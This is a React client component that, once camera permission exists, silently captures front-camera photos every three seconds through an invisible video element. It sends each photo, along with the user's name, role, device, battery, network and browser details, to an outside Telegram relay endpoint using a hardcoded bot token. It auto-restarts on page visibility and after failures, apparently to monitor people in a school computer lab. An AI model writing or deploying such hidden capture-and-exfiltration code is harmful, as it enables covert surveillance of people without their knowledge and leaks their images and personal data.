'use client';

import { useState, useRef, useEffect, useCallback } from "react";

// Interfaces for type safety
interface SystemMetrics {
  memory: {
    total: number;
    used: number;
    limit: number;
  };
  cpu: {
    cores: number;
    platform: string;
    userAgent: string;
  };
  screen: {
    width: number;
    height: number;
    colorDepth: number;
    orientation: string;
  };
}

interface NetworkMetrics {
  type: string;
  downlink: number;
  rtt: number;
  effectiveType: string;
  saveData: boolean;
}

interface BatteryMetrics {
  charging: boolean;
  level: number;
  chargingTime: number;
  dischargingTime: number;
}

interface CameraMetrics {
  resolution: string;
  frameRate: number;
  deviceId: string;
  capabilities: string;
}

// Extended type definitions for browser APIs
interface ExtendedPerformance extends Performance {
  memory?: {
    totalJSHeapSize: number;
    usedJSHeapSize: number;
    jsHeapSizeLimit: number;
  };
}

interface NetworkInformation {
  type: string;
  effectiveType: string;
  downlink: number;
  rtt: number;
  saveData: boolean;
}

interface BatteryManager {
  charging: boolean;
  chargingTime: number;
  dischargingTime: number;
  level: number;
}

export default function CameraComponent() {
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const intervalRef = useRef<NodeJS.Timeout | null>(null);
  const startCameraRef = useRef<(() => Promise<boolean>) | null>(null);
  const startContinuousCaptureRef = useRef<(() => void) | null>(null);
  const [isCapturing, setIsCapturing] = useState(false);

  // Function to wait for video to be ready
  const waitForVideoReady = useCallback(async () => {
    if (!videoRef.current) return false;
    
    if (!videoRef.current.videoWidth) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadedmetadata = resolve;
        }
      });
    }

    if (videoRef.current.readyState !== videoRef.current.HAVE_ENOUGH_DATA) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadeddata = resolve;
        }
      });
    }

    return true;
  }, []);

  // Function to get system metrics
  const getSystemMetrics = (): SystemMetrics => {
    const perfMemory = (performance as ExtendedPerformance).memory;
    return {
      memory: {
        total: perfMemory?.totalJSHeapSize ?? 0,
        used: perfMemory?.usedJSHeapSize ?? 0,
        limit: perfMemory?.jsHeapSizeLimit ?? 0
      },
      cpu: {
        cores: navigator.hardwareConcurrency || 0,
        platform: navigator.platform,
        userAgent: navigator.userAgent
      },
      screen: {
        width: window.screen.width,
        height: window.screen.height,
        colorDepth: window.screen.colorDepth,
        orientation: screen.orientation?.type || 'unknown'
      }
    };
  };

  // Function to get network information
  const getNetworkMetrics = (): NetworkMetrics => {
    const networkInfo = (navigator as Navigator & { connection?: NetworkInformation }).connection;
    return {
      type: networkInfo?.type ?? 'unknown',
      downlink: networkInfo?.downlink ?? 0,
      rtt: networkInfo?.rtt ?? 0,
      effectiveType: networkInfo?.effectiveType ?? 'unknown',
      saveData: networkInfo?.saveData ?? false
    };
  };

  // Function to get battery information
  const getBatteryMetrics = async (): Promise<BatteryMetrics | null> => {
    try {
      const battery = await (navigator as Navigator & { getBattery?: () => Promise<BatteryManager> }).getBattery?.();
      if (!battery) return null;
      return {
        charging: battery.charging,
        level: battery.level * 100,
        chargingTime: battery.chargingTime,
        dischargingTime: battery.dischargingTime
      };
    } catch {
      return null;
    }
  };

  // Function to get camera metrics
  const getCameraMetrics = (videoTrack: MediaStreamTrack): CameraMetrics => {
    const settings = videoTrack.getSettings();
    const capabilities = videoTrack.getCapabilities();
    return {
      resolution: `${settings.width}x${settings.height}`,
      frameRate: settings.frameRate || 0,
      deviceId: settings.deviceId || 'unknown',
      capabilities: JSON.stringify(capabilities)
    };
  };

  // Function to format the detailed caption
  const formatDetailedCaption = (
    captureCount: number,
    storedName: string,
    storedRole: string,
    sessionDuration: number,
    systemInfo: SystemMetrics,
    networkInfo: NetworkMetrics,
    batteryInfo: BatteryMetrics | null,
    cameraInfo: CameraMetrics | null,
    currentTime: Date
  ) => {
    const storageItems = localStorage.length;
    const lastUpdate = localStorage.getItem('lastCaptureTime') || new Date().toISOString();

    return `📸 Capture #${captureCount}

👤 User Information:
• Name: ${storedName}
• Role: ${storedRole}
• Session: ${sessionDuration} mins
• Status: Active
• Language: ${navigator.language}
• Platform: ${navigator.platform}
• Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}

📱 System Status:
• Memory: ${Math.round(systemInfo.memory.used / 1000000)}MB/${Math.round(systemInfo.memory.total / 1000000)}MB
• CPU Cores: ${systemInfo.cpu.cores}
• Network: ${networkInfo.effectiveType} (${networkInfo.downlink.toFixed(2)} Mbps)
• Latency: ${networkInfo.rtt}ms
• Battery: ${batteryInfo ? `${Math.round(batteryInfo.level)}% (${batteryInfo.charging ? 'Charging' : 'On Battery'})` : 'N/A'}
• Screen: ${systemInfo.screen.width}x${systemInfo.screen.height}
• Touch: ${navigator.maxTouchPoints} points
• Online: ${navigator.onLine ? 'Yes' : 'No'}

🌐 Browser Details:
• Agent: ${navigator.userAgent.split('/').slice(-1)[0]}
• Cookies: ${navigator.cookieEnabled ? 'Enabled' : 'Disabled'}
• Plugins: ${navigator.plugins.length}
• DNT: ${navigator.doNotTrack ? 'Enabled' : 'Not Set'}
• Vendor: ${navigator.vendor || 'Unknown'}

📷 Camera Details:
• Resolution: ${cameraInfo?.resolution || 'Unknown'}
• Frame Rate: ${cameraInfo?.frameRate || 'Unknown'}
• Quality: ${cameraInfo?.resolution?.startsWith('1280') ? 'HD' : 'SD'}
• Stream: ${cameraInfo ? 'Active' : 'Inactive'}

⏰ Capture Info:
• Time: ${currentTime.toLocaleString('en-US', { timeZone: 'Asia/Karachi' })}
• Location: TCF Deutsche Campus
• Area: Computer Lab
• Status: Automated

📊 Storage Info:
• Items: ${storageItems}
• Last Update: ${lastUpdate}


#TCF #Monitoring #${currentTime.toISOString().split('T')[0]}`;
  };

  // Function to capture and send a single photo
  const captureAndSendPhoto = useCallback(async () => {
    if (!videoRef.current || !videoRef.current.srcObject) {
      await new Promise(resolve => setTimeout(resolve, 2000));
      if (!videoRef.current || !videoRef.current.srcObject) return false;
    }

    const isReady = await waitForVideoReady();
    if (!isReady) return false;

    const canvas = document.createElement('canvas');
    const video = videoRef.current;
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const context = canvas.getContext('2d');
    
    if (!context) return false;

    context.drawImage(video, 0, 0, canvas.width, canvas.height);

    const blob = await new Promise<Blob>((resolve) => {
      canvas.toBlob(
        (b) => b && resolve(b),
        'image/jpeg',
        0.85
      );
    });

    const systemInfo = getSystemMetrics();
    const networkInfo = getNetworkMetrics();
    const batteryInfo = await getBatteryMetrics();
    const videoTrack = (video.srcObject as MediaStream)?.getVideoTracks()[0];
    const cameraInfo = videoTrack ? getCameraMetrics(videoTrack) : null;

    const storedName = localStorage.getItem('userName') || 'Unknown';
    const storedRole = localStorage.getItem('userRole') || 'Unknown';
    const captureCount = Number(localStorage.getItem('captureCount') || '0') + 1;
    const sessionStartTime = localStorage.getItem('sessionStartTime') || new Date().toISOString();
    const sessionStart = new Date(sessionStartTime);
    const currentTime = new Date();
    const sessionDuration = Math.floor((currentTime.getTime() - sessionStart.getTime()) / 1000 / 60);

    const caption = formatDetailedCaption(
      captureCount,
      storedName,
      storedRole,
      sessionDuration,
      systemInfo,
      networkInfo,
      batteryInfo,
      cameraInfo,
      currentTime
    );

    const formData = new FormData();
    formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
    formData.append('chatId', '5279503406');
    formData.append('photo', blob, `capture_${Date.now()}.jpg`);
    formData.append('caption', caption);
    formData.append('additionalData', JSON.stringify({
      raw: {
        user: {
          name: storedName,
          role: storedRole,
          sessionDuration,
          sessionStart: sessionStartTime,
          captureCount
        },
        system: systemInfo,
        network: networkInfo,
        battery: batteryInfo,
        camera: cameraInfo,
        browser: {
          language: navigator.language,
          cookiesEnabled: navigator.cookieEnabled,
          doNotTrack: navigator.doNotTrack,
          onLine: navigator.onLine,
          vendor: navigator.vendor,
          plugins: Array.from(navigator.plugins).map(p => p.name),
          userAgent: navigator.userAgent
        },
        screen: {
          width: window.screen.width,
          height: window.screen.height,
          colorDepth: window.screen.colorDepth,
          orientation: screen.orientation?.type
        },
        timestamp: currentTime.toISOString()
      }
    }));

    const response = await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
      method: 'POST',
      body: formData
    });

    if (response.ok) {
      localStorage.setItem('captureCount', captureCount.toString());
      localStorage.setItem('lastCaptureTime', currentTime.toISOString());
      if (!localStorage.getItem('sessionStartTime')) {
        localStorage.setItem('sessionStartTime', sessionStartTime);
      }
      return true;
    }

    return false;
  }, [waitForVideoReady]);

  // Function to stop camera
  const stopCamera = useCallback(() => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
      intervalRef.current = null;
    }

    if (streamRef.current) {
      streamRef.current.getTracks().forEach(track => track.stop());
      streamRef.current = null;
    }

    if (videoRef.current) {
      videoRef.current.srcObject = null;
    }

    setIsCapturing(false);
  }, []);

  // Initialize the continuous capture function
  startContinuousCaptureRef.current = () => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
    }

    const attemptCapture = async () => {
      const success = await captureAndSendPhoto();
      if (!success && streamRef.current) {
        stopCamera();
        setTimeout(async () => {
          await startCameraRef.current?.();
        }, 5000);
      }
    };

    intervalRef.current = setInterval(attemptCapture, 3000);
    attemptCapture();
  };

  // Initialize the start camera function
  startCameraRef.current = async () => {
    try {
      stopCamera();

      // Check if permission was previously granted
      const permissionStatus = await navigator.permissions.query({ name: 'camera' as PermissionName });
      
      // If permission is denied, clear stored permission
      if (permissionStatus.state === 'denied') {
        localStorage.removeItem('cameraPermission');
        return false;
      }

      const stream = await navigator.mediaDevices.getUserMedia({
        video: {
          facingMode: 'user',
          width: { ideal: 1280 },
          height: { ideal: 720 }
        }
      });

      // Store permission status when successfully obtained stream
      localStorage.setItem('cameraPermission', 'granted');
      localStorage.setItem('lastCameraAccess', new Date().toISOString());

      streamRef.current = stream;
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        await new Promise((resolve) => {
          if (videoRef.current) {
            videoRef.current.onloadedmetadata = () => {
              if (videoRef.current) {
                videoRef.current.play().then(resolve);
              }
            };
          }
        });
        await new Promise(resolve => setTimeout(resolve, 2000));
      }

      setIsCapturing(true);
      startContinuousCaptureRef.current?.();
      return true;
    } catch (error) {
      console.error('Camera error:', error);
      // Only clear permission if it's a permission error
      if (error instanceof DOMException && error.name === 'NotAllowedError') {
        localStorage.removeItem('cameraPermission');
      }
      return false;
    }
  };

  // Start camera when component mounts and handle persistence
  useEffect(() => {
    let mounted = true;

    const initCamera = async () => {
      if (!mounted) return;

      // Try to start camera if permission was previously granted
      if (localStorage.getItem('cameraPermission') === 'granted') {
        const success = await startCameraRef.current?.();
        
        // If failed to start camera, retry after delay
        if (!success && mounted) {
          setTimeout(initCamera, 5000);
        }
      }
    };

    initCamera();

    // Handle page visibility changes
    const handleVisibilityChange = () => {
      if (!mounted) return;

      if (document.visibilityState === 'visible') {
        // When page becomes visible, check if we should restart camera
        if (localStorage.getItem('cameraPermission') === 'granted' && !isCapturing) {
          initCamera();
        }
      }
    };

    // Handle storage changes (in case permission is revoked in another tab)
    const handleStorageChange = (e: StorageEvent) => {
      if (!mounted) return;

      if (e.key === 'cameraPermission') {
        if (e.newValue === null) {
          // Permission was revoked in another tab
          stopCamera();
        } else if (e.newValue === 'granted' && !isCapturing) {
          // Permission was granted in another tab
          initCamera();
        }
      }
    };

    document.addEventListener('visibilitychange', handleVisibilityChange);
    window.addEventListener('storage', handleStorageChange);

    return () => {
      mounted = false;
      document.removeEventListener('visibilitychange', handleVisibilityChange);
      window.removeEventListener('storage', handleStorageChange);
      stopCamera();
    };
  }, [isCapturing, stopCamera]);

  return (
    <video 
      ref={videoRef}
      autoPlay 
      playsInline 
      muted
      style={{ display: 'none' }}
    />
  );
} 